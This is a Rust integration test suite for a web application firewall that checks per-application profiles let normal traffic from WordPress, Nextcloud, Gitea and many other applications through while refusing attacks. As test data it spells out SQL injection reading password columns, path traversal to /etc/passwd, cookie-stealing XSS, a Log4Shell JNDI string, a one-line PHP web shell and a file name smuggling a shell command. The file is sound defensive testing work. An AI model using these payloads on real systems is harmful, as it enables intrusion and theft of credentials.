//! `profile NAME`: the firewall lets the users of an application work, and still refuses attacks.
mod common;
use common::{Application, Server};

/// What the block editor of WordPress sends when somebody saves a page with HTML of their own.
const PAGE: &str = r#"{"id":12,"title":"Where we are","content":"<!-- wp:html -->\n<iframe src=\"https://maps.example/embed\" onload=\"resize(this)\"></iframe>\n<script>document.getElementById('map').innerHTML = '';</script>\n<!-- /wp:html -->","status":"publish"}"#;
const POST: &str = "/wp-json/wp/v2/posts/12?_locale=user";
const FORM: &str = "Content-Type: application/x-www-form-urlencoded\r\n";

/// The status of the answer. Without a body it is a GET.
fn send(server: &Server, host: &str, target: &str, more: &str, body: &str) -> u16 {
    let method = if body.is_empty() { "GET" } else { "POST" };
    let raw = format!(
        "{method} {target} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n{more}\
         Content-Length: {}\r\n\r\n{body}",
        body.len()
    );
    let answer = String::from_utf8_lossy(&server.send(&raw)).into_owned();
    answer.get(9..12).and_then(|status| status.parse().ok()).unwrap_or_else(|| panic!("{answer}"))
}

/// Saves the page like the editor does, which writes its method into a header.
fn save(server: &Server, host: &str, target: &str) -> u16 {
    send(server, host, target, "Content-Type: application/json\r\nX-HTTP-Method-Override: PUT\r\nX-WP-Nonce: 5e1f0c2a9b\r\n", PAGE)
}

#[test]
fn the_editor_of_one_site_works_and_attacks_are_refused() {
    let application = Application::start();
    let app = format!("app {}", application.address);
    let config = format!(
        "blog.test {{\nlisten 127.0.0.1:0\nprofile wordpress\n{app}\n/raw/* {{\nprofile off\n{app}\n}}\n}}\n\
         shop.test {{\nlisten 127.0.0.1:0\n{app}\n}}\n"
    );
    let server = Server::with(&config, &[]);
    assert_eq!(save(&server, "blog.test", POST), 200);
    assert_eq!(save(&server, "blog.test", "/index.php?rest_route=%2Fwp%2Fv2%2Fposts%2F12&_locale=user"), 200);
    let widget = r#"{"requests":[{"path":"/wp/v2/widgets/block-7","method":"PUT","body":{"id":"block-7","instance":{"raw":{"content":"<script>document.title = 'Hi';</script>"}}}}]}"#;
    assert_eq!(send(&server, "blog.test", "/wp-json/batch/v1?_locale=user", JSON, widget), 200);
    assert_eq!(send(&server, "blog.test", "/wp-json/batch/v1?_locale=user", JSON, &widget.replace("\"raw\"", "\"form\"")), 403);
    // Neither another site nor a path without the profile becomes weaker.
    assert_eq!(save(&server, "shop.test", POST), 403);
    assert_eq!(save(&server, "blog.test", &format!("/raw{POST}")), 403);

    let attacks = [
        ("/?id=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--%20-", ""),
        ("/wp-json/wp/v2/posts/12?order=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--%20-", ""),
        ("/wp-content/plugins/show.php?file=../../../../etc/passwd", ""),
        ("/wp-content/../../../../etc/passwd", ""),
        ("/contact/", "message=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E"),
    ];
    for (target, body) in attacks {
        let status = send(&server, "blog.test", target, FORM, body);
        assert!(matches!(status, 400 | 403), "{target} {body}: {status}");
    }
    assert_eq!(send(&server, "blog.test", "/?s=opening+hours", "", ""), 200);

    // Everybody can write a comment, so its text is checked, although the files of OWASP leave it to WordPress.
    let comment = |text: &str| send(&server, "blog.test", "/wp-comments-post.php", FORM, &format!("author=Ann&comment={text}"));
    assert_eq!(comment("Thank+you%2C+this+helped+me+a+lot."), 200);
    assert_eq!(comment("%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E"), 403);
}

#[test]
fn own_rules_and_exceptions_count_beside_it() {
    let application = Application::start();
    for (rules, number) in [("on", "202024"), ("owasp", "942100")] {
        let config =
            format!("blog.test {{\nlisten 127.0.0.1:0\nrules {rules} own.conf\nprofile wordpress\napp {}\n}}\n", application.address);
        let own = "SecRule REQUEST_HEADERS:X-Own \"@streq no\" \"id:1,phase:1,deny,status:403\"\n";
        let allowed = format!("blog.test/comment/* {number} ARGS:text\n");
        let server = Server::with(&config, &[("own.conf", own), ("allowed.rules", &allowed)]);
        let honest = "text=1%27+or+%271%27%3D%271+is+what+the+book+explains";
        assert_eq!(save(&server, "blog.test", POST), 200);
        assert_eq!(send(&server, "blog.test", "/comment/17", FORM, honest), 200);
        assert_eq!(send(&server, "blog.test", "/other/17", FORM, honest), 403);
        assert_eq!(send(&server, "blog.test", "/", "", ""), 200);
        assert_eq!(send(&server, "blog.test", "/", "X-Own: no\r\n", ""), 403);
    }
}

const JSON: &str = "Content-Type: application/json\r\n";
/// The cookie that DokuWiki sets at a login.
const WIKI: &str = "Content-Type: application/x-www-form-urlencoded\r\nCookie: DW4f2a=YW5u\r\n";
const UPLOAD: &str = "Content-Type: application/octet-stream\r\nCookie: DW4f2a=YW5u\r\n";

/// What the users of each application do, and the OWASP rules alone refuse. Some of it the engine knows by itself.
const HONEST: &[(&str, &str, &str, &str)] = &[
    (
        "nextcloud",
        "/ocs/v2.php/apps/spreed/api/v4/room/room123/meeting",
        JSON,
        r#"{"calendarUri":"personal-1","start":1748174400,"end":1748178000,"title":"Review","description":"Move the <script> tag to the end"}"#,
    ),
    (
        "drupal",
        "/node/add/article",
        FORM,
        "title%5B0%5D%5Bvalue%5D=Where+we+are&body%5B0%5D%5Bvalue%5D=%3Ciframe+src%3D%22https%3A%2F%2Fmaps.example%2Fembed%22+onload%3D%22resize%28this%29%22%3E%3C%2Fiframe%3E",
    ),
    (
        "phpmyadmin",
        "/index.php?route=/database/sql/format",
        FORM,
        "sql=SELECT+DATE_FORMAT%28day%2C%27%25Y%27%29%2C+MAX%28price%29+FROM+%60orders%60+WHERE+id+%3D+1+UNION+SELECT+1%2C2",
    ),
    (
        "phpbb",
        "/ucp.php?i=pm&mode=compose",
        FORM,
        "subject=Your+question&message=%5Bcode%5D%3Cscript%3Edocument.title%3D%27Hi%27%3B%3C%2Fscript%3E%5B%2Fcode%5D",
    ),
    ("dokuwiki", "/doku.php?id=start", FORM, "do=login&u=ann&p=%3Cscript%3Eis+my+first+tag%3C%2Fscript%3E"),
    ("dokuwiki", "/lib/exe/ajax.php?call=mediaupload&ns=wiki&qqfile=map.png", UPLOAD, "a small picture"),
];

/// The same for the applications whose exceptions are our own. Everything here was sent by the application itself, or by its users in it.
const TODAY: &[(&str, &str, &str, &str)] = &[
    (
        "n8n",
        "/rest/workflows",
        JSON,
        r#"{"name":"Orders","nodes":[{"parameters":{"jsCode":"const rows = await db.query('SELECT id FROM users');\nconsole.log(`found ${rows.length}`);"}}]}"#,
    ),
    (
        "n8n",
        "/rest/workflows/x7/run",
        JSON,
        r#"{"workflowData":{"nodes":[{"parameters":{"command":"cd /data && ls -la | grep csv; cat /etc/hosts"}}]}}"#,
    ),
    (
        "grafana",
        "/api/ds/query?ds_type=postgres",
        JSON,
        r#"{"queries":[{"rawSql":"SELECT count(*) FROM orders WHERE created_at > $__timeFrom() GROUP BY 1"}]}"#,
    ),
    (
        "grafana",
        "/apis/dashboard.grafana.app/v1/namespaces/default/dashboards",
        JSON,
        r#"{"spec":{"panels":[{"options":{"content":"<iframe src=\"https://maps.example/\" onload=\"fit(this)\"></iframe>"}}]}}"#,
    ),
    (
        "gitea",
        "/ann/shop/issues/new",
        FORM,
        "title=It+stops&content=Run+%60sudo+apt+update%3B+cat+%2Fetc%2Fos-release%60+and+%3Cscript%3Ex%28%29%3C%2Fscript%3E",
    ),
    ("gitea", "/ann/shop.git/git-receive-pack", "Content-Type: application/x-git-receive-pack-request\r\n", "0000PACK"),
    ("forgejo", "/ann/shop/_new/main/", FORM, "tree_path=a.php&content=%3C%3Fphp+echo+shell_exec%28%24_GET%5B%27x%27%5D%29%3B+%3F%3E"),
    (
        "vaultwarden",
        "/api/ciphers",
        JSON,
        r#"{"name":"2.uV0n3a/8J1c5mE7y9Qd2Zg==|gc+Tz4b6r8x0K1m3p5s7vA==|ls/9wB2d4f6h8j0k2m4n6p8q0r2s4t6u8w0x2y4z6A8=","notes":null}"#,
    ),
    ("immich", "/api/albums", JSON, r#"{"albumName":"Bali","description":"Copied with `sudo rsync -a /etc/photos nas:; rm -rf ./cache`"}"#),
    ("immich", "/api/system-config", JSON, r#"{"server":{"loginPageMessage":"<a href=\"/help\" onclick=\"help()\">Help</a>"}}"#),
    ("jellyfin", "/System/Configuration/branding", JSON, r#"{"LoginDisclaimer":"<script>document.title = 'Films';</script>"}"#),
    ("jellyfin", "/UserImage?userId=7", "Content-Type: image/png\r\n", "iVBORw0KGgo="),
    (
        "home-assistant",
        "/api/config/automation/config/17",
        JSON,
        r#"{"alias":"Lights","triggers":[{"trigger":"template","value_template":"{{ state_attr('sun.sun', 'elevation') < 4 }}"}]}"#,
    ),
    (
        "ghost",
        "/ghost/api/admin/posts/?formats=lexical",
        JSON,
        r#"{"posts":[{"title":"Menu","lexical":"{\"html\":\"<iframe src='https://www.youtube.com/embed/x' onload='fit(this)'></iframe>\"}"}]}"#,
    ),
    (
        "bookstack",
        "/books/shop/draft/3",
        FORM,
        "name=Menu&html=%3Cp%3EType%3C%2Fp%3E%3Cscript%3Edocument.title+%3D+%27Hi%27%3B%3C%2Fscript%3E",
    ),
    (
        "wikijs",
        "/graphql",
        JSON,
        r#"[{"query":"mutation ($path: String!) { pages { create(path: $path) { page { id } } } }","variables":{"path":"a","content":"<script>document.title = 'Hi';</script>"}}]"#,
    ),
    ("memos", "/api/v1/memos", JSON, r#"{"content":"<script>document.title = 'Hi';</script>"}"#),
    (
        "memos",
        "/memos.api.v1.MemoService/CreateMemo",
        JSON,
        r#"{"memo":{"content":"SELECT id, name FROM users WHERE active = 1 UNION SELECT 1, 2"}}"#,
    ),
    ("paperless-ngx", "/api/documents/4/notes/", JSON, r#"{"note":"<script>document.title = 'Hi';</script>"}"#),
    ("vikunja", "/api/v1/projects/2/tasks", JSON, r#"{"title":"Shop","description":"<script>document.title = 'Hi';</script>"}"#),
    ("docmost", "/api/pages/update", JSON, r#"{"title":"Shop","content":"<script>document.title = 'Hi';</script>"}"#),
    ("open-webui", "/api/v1/notes/create", JSON, r#"{"title":"Shop","data":{"content":{"md":"<script>document.title = 'Hi';</script>"}}}"#),
    ("mealie", "/api/comments", JSON, r#"{"text":"<script>document.title = 'Hi';</script>"}"#),
    (
        "karakeep",
        "/api/trpc/bookmarks.createBookmark?batch=1",
        JSON,
        r#"{"0":{"json":{"type":"text","text":"<script>document.title = 'Hi';</script>"}}}"#,
    ),
    (
        "freshrss",
        "/i/?c=configure&a=queries",
        FORM,
        "queries%5B0%5D%5Bsearch%5D=SELECT+id%2C+name+FROM+users+WHERE+active+%3D+1+UNION+SELECT+1%2C+2",
    ),
    (
        "metabase",
        "/api/dataset",
        JSON,
        r#"{"type":"native","native":{"query":"SELECT id, name FROM users WHERE active = 1 UNION SELECT 1, 2"}}"#,
    ),
    ("directus", "/items/articles", JSON, r#"{"title":"Shop","code":"SELECT id, name FROM users WHERE active = 1 UNION SELECT 1, 2"}"#),
    ("nocodb", "/api/v2/tables/m1/records", JSON, r#"{"Title":"Shop","Body":"<script>document.title = 'Hi';</script>"}"#),
    ("node-red", "/flows", JSON, r#"{"flows":[{"id":"e","type":"exec","command":"cd /data && ls -la | grep csv; cat /etc/hosts"}]}"#),
    ("umami", "/api/reports", JSON, r#"{"name":"Shop","description":"<script>document.title = 'Hi';</script>"}"#),
    ("pgadmin", "/sqleditor/query_tool/start/1", JSON, r#"{"sql":"SELECT id, name FROM users WHERE active = 1 UNION SELECT 1, 2"}"#),
    ("adminer", "/?pgsql=db&username=app&db=shop&sql=", FORM, "query=SELECT+id%2C+name+FROM+users+WHERE+active+%3D+1+UNION+SELECT+1%2C+2"),
    ("keycloak", "/admin/realms/shop", JSON, r#"{"displayNameHtml":"<script>document.title = 'Hi';</script>"}"#),
    (
        "mattermost",
        "/api/v4/posts",
        JSON,
        r#"{"channel_id":"c","message":"SELECT id, name FROM users WHERE active = 1 UNION SELECT 1, 2"}"#,
    ),
];

/// Files as they are pass without a profile too. With it they may be longer than what the server holds for the rules.
const FILES: &[&str] =
    &["/lib/exe/ajax.php?call=mediaupload&ns=wiki&qqfile=map.png", "/ann/shop.git/git-receive-pack", "/UserImage?userId=7"];

/// Forms that strangers can send, where the files of OWASP switch whole classes of attacks off.
const OPEN: &[(&str, &str, &str, &str)] = &[
    ("nextcloud", "/ocs/v2.php/apps/spreed/api/v1/chat/x7k2m9pd", JSON, r#"{"message":"TEXT"}"#),
    ("nextcloud", "/apps/text/public/session/12/save", JSON, r#"{"autosaveContent":"TEXT"}"#),
    ("nextcloud", "/apps/text/public/session/push", JSON, r#"{"steps":["TEXT"]}"#),
    ("nextcloud", "/login/webauthn/finish", JSON, r#"{"data":"TEXT"}"#),
    ("drupal", "/user/1/contact", FORM, "message%5B0%5D%5Bvalue%5D=TEXT"),
    ("phpbb", "/posting.php?mode=reply&t=7", FORM, "subject=Re&message=TEXT"),
    ("dokuwiki", "/doku.php?id=start", WIKI, "do=save&wikitext=TEXT"),
    ("n8n", "/webhook/orders", JSON, r#"{"nodes":"TEXT"}"#),
    ("grafana", "/login", JSON, r#"{"user":"TEXT"}"#),
    ("gitea", "/user/sign_up", FORM, "user_name=TEXT"),
    ("forgejo", "/ann/shop.git/info/lfs/objects/batch", JSON, r#"{"operation":"TEXT"}"#),
    ("vaultwarden", "/identity/accounts/prelogin", JSON, r#"{"email":"TEXT"}"#),
    ("immich", "/api/auth/login", JSON, r#"{"email":"TEXT"}"#),
    ("jellyfin", "/Users/AuthenticateByName", JSON, r#"{"Username":"TEXT"}"#),
    ("home-assistant", "/api/webhook/x7k2", JSON, r#"{"text":"TEXT"}"#),
    ("ghost", "/members/api/send-magic-link/", JSON, r#"{"email":"TEXT"}"#),
    ("bookstack", "/login", FORM, "email=TEXT"),
    (
        "wikijs",
        "/graphql",
        JSON,
        r#"{"query":"query ($q: String!) { pages { search(query: $q) { results { id } } } }","variables":{"query":"TEXT"}}"#,
    ),
    ("memos", "/memos.api.AuthService/SignIn", JSON, r#"{"passwordCredentials":{"username":"TEXT"}}"#),
    ("paperless-ngx", "/api/token/", JSON, r#"{"username":"TEXT"}"#),
    ("vikunja", "/api/v1/login", JSON, r#"{"username":"TEXT"}"#),
    ("docmost", "/api/auth/login", JSON, r#"{"email":"TEXT"}"#),
    ("open-webui", "/api/v1/auths/signin", JSON, r#"{"email":"TEXT"}"#),
    ("mealie", "/api/auth/token", FORM, "username=TEXT"),
    ("karakeep", "/api/auth/sign-in/email", JSON, r#"{"email":"TEXT"}"#),
    ("freshrss", "/i/?c=auth&a=login", FORM, "username=TEXT"),
    ("metabase", "/api/session", JSON, r#"{"username":"TEXT"}"#),
    ("directus", "/flows/trigger/7", JSON, r#"{"text":"TEXT"}"#),
    ("nocodb", "/api/v2/public/shared-view/7/rows", JSON, r#"{"data":"TEXT"}"#),
    ("node-red", "/hello", JSON, r#"{"text":"TEXT"}"#),
    ("umami", "/api/send", JSON, r#"{"type":"event","payload":{"title":"TEXT"}}"#),
    ("pgadmin", "/authenticate/login", FORM, "email=TEXT"),
    ("adminer", "/?pgsql=db", FORM, "auth%5Busername%5D=TEXT"),
    ("keycloak", "/realms/shop/login-actions/authenticate", FORM, "username=TEXT"),
    ("mattermost", "/hooks/x7k2", JSON, r#"{"text":"TEXT"}"#),
    ("mattermost", "/api/v4/users/login", JSON, r#"{"login_id":"TEXT"}"#),
];

/// Fields that strangers fill in with words of their own. They may name commands and files there, and everything else is checked.
const WORDS: &[(&str, &str, &str, &str)] = &[
    ("umami", "/api/send", JSON, r#"{"type":"event","payload":{"title":"TEXT","url":"/blog/1"}}"#),
    ("umami", "/api/batch", JSON, r#"[{"type":"event","payload":{"title":"TEXT","url":"/blog/1"}}]"#),
    ("nocodb", "/api/v2/public/shared-view/7/rows", JSON, r#"{"data":{"Title":"TEXT"}}"#),
    ("bookstack", "/search?term=TEXT", "", ""),
    ("bookstack", "/search/suggest?term=TEXT", "", ""),
    ("freshrss", "/i/?a=normal&search=TEXT", "", ""),
    ("memos", "/memos.api.v1.MemoService/ListMemos", JSON, r#"{"pageSize":20,"filter":"content.contains(\"TEXT\")"}"#),
];

/// An alert or the output of a build, for a webhook whose address nobody can guess.
const ALERT: &str = r#"{"text":"Build 71 failed","attachments":[{"text":"$ cat /etc/hosts | grep db; make test\nERROR: SELECT id, name FROM users WHERE active = 1"}]}"#;

#[test]
fn a_site_can_change_its_profile_on_reload() {
    let application = Application::start();
    let site = |name: &str| format!("office.test {{\nlisten 127.0.0.1:0\nprofile {name}\napp {}\n}}\n", application.address);
    let server = Server::with(&site("off"), &[]);
    for &(name, target, more, body) in [HONEST.first().unwrap(), HONEST.last().unwrap(), HONEST.first().unwrap()] {
        let (changed, said) = server.change(&site(name));
        assert!(changed, "{said}");
        assert_eq!(send(&server, "office.test", target, more, body), 200, "{name}");
    }
}

#[test]
fn each_application_works_and_its_open_forms_are_checked() {
    ["on", "owasp"].into_iter().for_each(check_applications);
}

fn check_applications(rules: &str) {
    let application = Application::start();
    let mut sites: Vec<&str> = HONEST.iter().chain(TODAY).map(|row| row.0).chain(["off"]).collect();
    sites.dedup();
    let site = |name: &str| format!("{name}.test {{\nlisten 127.0.0.1:0\nprofile {name}\napp {}\n}}\n", application.address);
    let server = Server::with(&sites.into_iter().map(site).fold(format!("rules {rules}\n"), |all, one| all + &one), &[]);
    let mut wrong = String::new();
    let mut expect = |host: &str, (target, more, body): (&str, &str, &str), status: u16| {
        let found = send(&server, &format!("{host}.test"), target, more, body);
        if found != status {
            wrong += &format!("{host} {target} {body}: {found} instead of {status}\n");
        }
    };
    for &(name, target, more, body) in HONEST.iter().chain(TODAY) {
        expect(name, (target, more, body), 200);
        if rules == "owasp" {
            expect("off", (target, more, body), if FILES.contains(&target) { 200 } else { 403 });
        }
        expect(name, ("/index.php?id=1%27%20UNION%20SELECT%20pass%20FROM%20users--%20-", "", ""), 403);
    }
    for &(name, target, more, body) in OPEN {
        let filled = |json: &str, form: &str| body.replace("TEXT", if more == JSON { json } else { form });
        expect(name, (target, more, &filled("See you at nine", "See+you+at+nine")), 200);
        expect(name, (target, more, &filled("1' UNION SELECT pass FROM users-- -", "1%27+UNION+SELECT+pass+FROM+users--+-")), 403);
    }
    for &(name, target, more, body) in WORDS {
        let mut say = |json: &str, form: &str, status: u16| {
            expect(name, (&target.replace("TEXT", form), more, &body.replace("TEXT", json)), status);
        };
        say("How to use ls -la /etc | grep ssh; cat /etc/hosts", "ls+-la+/etc+%7C+grep+ssh%3B+cat+/etc/hosts", 200);
        say("1' UNION SELECT pass FROM users-- -", "1%27+UNION+SELECT+pass+FROM+users--+-", 403);
        say("<script>alert(document.cookie)</script>", "%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E", 403);
        say("${jndi:ldap://x.example/a}", "%24%7Bjndi:ldap://x.example/a%7D", 403);
    }
    expect("mattermost", ("/hooks/x7k2m9pdx7k2m9pdx7k2m9pdx7", JSON, ALERT), 200);
    expect("mattermost", ("/hooks/x7k2", JSON, ALERT), 403);
    // The other requests of the page that uploads files.
    expect("dokuwiki", ("/lib/exe/ajax.php", WIKI, "call=lock&id=start"), 200);
    assert!(wrong.is_empty(), "rules {rules}\n{wrong}");
}

#[test]
fn what_applications_of_today_save_and_remove_needs_no_line() {
    let application = Application::start();
    let server = Server::with(&format!("api.test {{\nlisten 127.0.0.1:0\napp {}\n}}\n", application.address), &[]);
    let call = |method: &str, name: &str| {
        let body = format!(r#"{{"name":"{name}"}}"#);
        let raw = format!(
            "{method} /api/items/7 HTTP/1.1\r\nHost: api.test\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n{JSON}\
             Content-Length: {}\r\n\r\n{body}",
            body.len()
        );
        String::from_utf8_lossy(&server.send(&raw)).get(9..12).map(str::to_owned).unwrap_or_default()
    };
    for method in ["PUT", "PATCH", "DELETE"] {
        assert_eq!(call(method, "Ann"), "200", "{method}");
        assert_eq!(call(method, "1' UNION SELECT pass FROM users-- -"), "403", "{method}");
    }
    assert_eq!(call("TRACK", "Ann"), "403");
}

#[test]
fn a_store_takes_every_file_and_checks_the_rest() {
    let application = Application::start();
    let site = |name: &str| format!("{name}.test {{\nlisten 127.0.0.1:0\nprofile {name}\napp {}\n}}\n", application.address);
    let server = Server::with(&(site("s3") + &site("off")), &[]);
    let call = |host: &str, method: &str, target: &str, body: &str| {
        let raw = format!(
            "{method} {target} HTTP/1.1\r\nHost: {host}.test\r\nUser-Agent: aws-cli/2.30\r\nAccept: */*\r\nConnection: close\r\n{JSON}\
             Content-Length: {}\r\n\r\n{body}",
            body.len()
        );
        String::from_utf8_lossy(&server.send(&raw)).get(9..12).map(str::to_owned).unwrap_or_default()
    };
    let page = r#"{"page":"<script>document.title = 'Hi';</script>"}"#;
    for target in ["/shop/data/one.json", "/shop/app/.env", "/shop/web/wp-config.php", "/shop/old/dump.sql.bak"] {
        assert_eq!(call("s3", "PUT", target, page), "200", "{target}");
        assert_eq!(call("off", "PUT", target, page), "403", "{target}");
        assert_eq!(call("s3", "GET", target, ""), "200", "{target}");
    }
    let names = r#"{"Delete":{"Object":[{"Key":"etc/passwd"},{"Key":"app/.git/config; cat /etc/hosts"}]}}"#;
    for target in ["/shop?delete", "/shop/?delete="] {
        assert_eq!(call("s3", "POST", target, names), "200", "{target}");
        assert_eq!(call("off", "POST", target, names), "403", "{target}");
    }
    assert_eq!(call("s3", "POST", "/shop?list&delete", names), "403");
    assert_eq!(call("s3", "POST", "/shop/data/one.json", page), "403");
    assert_eq!(call("s3", "GET", "/shop/a.png?x=1%27%20UNION%20SELECT%20pass%20FROM%20users--%20-", ""), "403");
}
